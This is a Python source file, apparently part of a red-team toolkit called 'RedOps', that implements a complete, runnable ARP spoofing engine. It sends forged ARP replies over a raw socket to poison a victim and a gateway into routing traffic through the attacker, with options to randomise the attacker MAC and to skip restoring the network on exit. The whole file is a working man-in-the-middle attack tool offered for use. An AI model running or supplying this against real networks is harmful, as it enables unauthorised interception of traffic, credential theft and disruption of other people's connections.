#!/usr/bin/env python3
"""Bundled ARP spoofing engine for RedOps (stdlib only, needs root).

Sends ARP replies claiming "gateway is at <attacker-mac>" to the victim and
"target is at <attacker-mac>" to the gateway, once per second, until killed.
On exit it heals the network by re-announcing the real MAC addresses.

Usage:
  bundled_arpspoof.py -i wlan0 -t <victim-ip> -g <gateway-ip>
                       [--tgt-mac XX:..] [--gw-mac XX:..] [--no-restore]
"""

import argparse
import os
import signal
import socket
import struct
import sys
import time

ETH_P_ARP = 0x0806
ARP_REPLY = 2

_running = True


def _stop(signum, frame):
    global _running
    _running = False


def ip_to_bytes(ip: str) -> bytes:
    return bytes(int(x) for x in ip.split("."))


def mac_to_bytes(mac: str) -> bytes:
    return bytes(int(p, 16) for p in mac.split(":"))


def bytes_to_mac(raw: bytes) -> str:
    return ":".join(f"{b:02x}" for b in raw)


def get_iface_mac(iface: str) -> str:
    with open(f"/sys/class/net/{iface}/address", "r", encoding="utf-8") as fh:
        return fh.read().strip()


def lookup_arp_cache(ip: str):
    """Try /proc/net/arp to resolve a MAC (best effort, no root needed)."""
    try:
        with open("/proc/net/arp", "r", encoding="utf-8", errors="ignore") as fh:
            for line in fh.readlines()[1:]:
                parts = line.split()
                if len(parts) >= 4 and parts[0] == ip and parts[3] != "00:00:00:00:00:00":
                    return parts[3]
    except OSError:
        pass
    return None


def build_reply(dst_mac: bytes, src_mac: bytes,
                sender_ip: bytes, sender_mac: bytes,
                target_ip: bytes, target_mac: bytes) -> bytes:
    eth = struct.pack("!6s6sH", dst_mac, src_mac, ETH_P_ARP)
    arp = struct.pack("!HHBBH6s4s6s4s",
                      1,            # hardware type: ethernet
                      0x0800,       # protocol type: IPv4
                      6, 4,         # hw/proto lengths
                      ARP_REPLY,    # operation: reply
                      sender_mac, sender_ip,
                      target_mac, target_ip)
    return eth + arp


def main():
    ap = argparse.ArgumentParser(description="RedOps bundled ARP spoofer")
    ap.add_argument("-i", "--interface", required=True)
    ap.add_argument("-t", "--target", required=True, help="victim IP")
    ap.add_argument("-g", "--gateway", required=True, help="gateway IP")
    ap.add_argument("--tgt-mac", help="victim MAC (auto from ARP cache)")
    ap.add_argument("--gw-mac", help="gateway MAC (auto from ARP cache)")
    ap.add_argument("--fake-mac", action="store_true",
                    help="use a random attacker MAC instead of the iface MAC")
    ap.add_argument("--no-restore", action="store_true",
                    help="do not heal the network on exit")
    ap.add_argument("--interval", type=float, default=1.0)
    args = ap.parse_args()

    signal.signal(signal.SIGINT, _stop)
    signal.signal(signal.SIGTERM, _stop)

    try:
        attacker_mac = get_iface_mac(args.interface)
    except OSError:
        print(f"[!] cannot read MAC of {args.interface}", file=sys.stderr)
        return 2
    if args.fake_mac:
        import random
        attacker_mac = "02:" + ":".join(f"{random.randrange(256):02x}" for _ in range(5))

    tgt_mac = args.tgt_mac or lookup_arp_cache(args.target)
    gw_mac = args.gw_mac or lookup_arp_cache(args.gateway)
    if not tgt_mac or not gw_mac:
        print("[!] could not resolve victim/gateway MACs - pass --tgt-mac/--gw-mac "
              "or populate the ARP cache first (ping them)", file=sys.stderr)
        return 3

    B = lambda s: s.encode() if isinstance(s, str) else s  # noqa: E731
    attacker_b = mac_to_bytes(attacker_mac)
    tgt_mac_b = mac_to_bytes(tgt_mac)
    gw_mac_b = mac_to_bytes(gw_mac)
    tgt_ip_b = ip_to_bytes(args.target)
    gw_ip_b = ip_to_bytes(args.gateway)
    bcast = b"\xff" * 6

    try:
        sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ARP))
        sock.bind((args.interface, 0))
    except PermissionError:
        print("[!] root required for raw sockets", file=sys.stderr)
        return 4
    except OSError as exc:
        print(f"[!] socket error: {exc}", file=sys.stderr)
        return 4

    print(f"[*] spoofing {args.target} ({tgt_mac}) <-> {args.gateway} ({gw_mac}) "
          f"as {attacker_mac} on {args.interface}")

    victim_frame = build_reply(tgt_mac_b, attacker_b, gw_ip_b, attacker_b,
                               tgt_ip_b, tgt_mac_b)
    gw_frame = build_reply(bcast, attacker_b, tgt_ip_b, attacker_b,
                           gw_ip_b, gw_mac_b)

    count = 0
    while _running:
        try:
            sock.sendto(victim_frame, (args.interface, 0))
            sock.sendto(gw_frame, (args.interface, 0))
            count += 1
            if count % 10 == 1:
                print(f"[*] sent {count * 2} ARP replies", flush=True)
        except OSError:
            pass
        time.sleep(args.interval)

    if not args.no_restore:
        # heal: tell both sides the truth again
        try:
            sock.sendto(build_reply(tgt_mac_b, attacker_b, gw_ip_b, gw_mac_b,
                                    tgt_ip_b, tgt_mac_b), (args.interface, 0))
            sock.sendto(build_reply(bcast, attacker_b, tgt_ip_b, gw_mac_b,
                                    gw_ip_b, gw_mac_b), (args.interface, 0))
            print("[*] network restored")
        except OSError:
            pass
    sock.close()
    print(f"[*] done ({count} spoof rounds)")
    return 0


if __name__ == "__main__":
    sys.exit(main())
